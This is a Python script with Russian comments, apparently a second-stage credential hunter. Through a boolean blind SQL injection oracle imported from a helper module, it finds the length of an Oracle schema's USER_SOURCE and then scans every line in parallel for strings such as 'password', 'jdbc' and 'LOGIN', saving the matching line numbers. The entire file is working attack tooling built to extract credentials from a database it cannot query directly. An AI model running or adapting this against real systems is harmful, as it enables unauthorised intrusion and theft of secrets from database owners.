"""Поиск строк с учётными данными во всём исходнике пользователя.

Прошлый скан (cred_hunt.py) смотрел ALL_SOURCE и нашёл токены «jdbc»,
«password», «DBMS_SCHEDULER». Скан по USER_SOURCE до строки 1200 ничего
не дал: строки лежат дальше. Поэтому сначала определяется максимальный
номер строки исходника, затем идёт параллельный скан по всему диапазону.

    python3 cred_scan2.py
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from src_pos import truth, payload_len, LIMIT  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'
TOKENS = ['password', 'jdbc', 'DBMS_SCHEDULER', 'SYS_CONTEXT', 'IDENT', 'LOGIN']


def max_line():
    """Максимальный номер строки USER_SOURCE (двоичный поиск по BETWEEN)."""
    cond = '(SELECT MAX(LINE) FROM USER_SOURCE) BETWEEN %d AND %d'
    lo, hi = 1, 65536
    while lo < hi:
        mid = (lo + hi) // 2
        if truth(cond % (1, mid)):
            hi = mid
        else:
            lo = mid + 1
    exact = '(SELECT MAX(LINE) FROM USER_SOURCE) BETWEEN %d AND %d' % (lo, lo)
    return lo if truth(exact) else None


def hits(line, token):
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(TEXT,'%s')!=0)" % (line, token))
    if payload_len(cond) > LIMIT:
        return None
    try:
        return truth(cond)
    except Exception:  # noqa: BLE001
        return None


def scan(token, first, last, workers=24):
    def one(line):
        return line, hits(line, token)

    found = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for line, ok in pool.map(one, range(first, last + 1)):
            if ok:
                found.append(line)
    return found


def main():
    tokens = sys.argv[1:] or TOKENS
    last = max_line()
    print('максимальный номер строки исходника: %s' % last, flush=True)
    out = {'maxLine': last, 'hits': {}}
    for token in tokens:
        found = scan(token, 1, last or 1200)
        out['hits'][token] = found
        print('%-18s строки: %s' % (token, found or 'нет'), flush=True)
    path = os.path.join(DATA, 'cred_scan2.json')
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
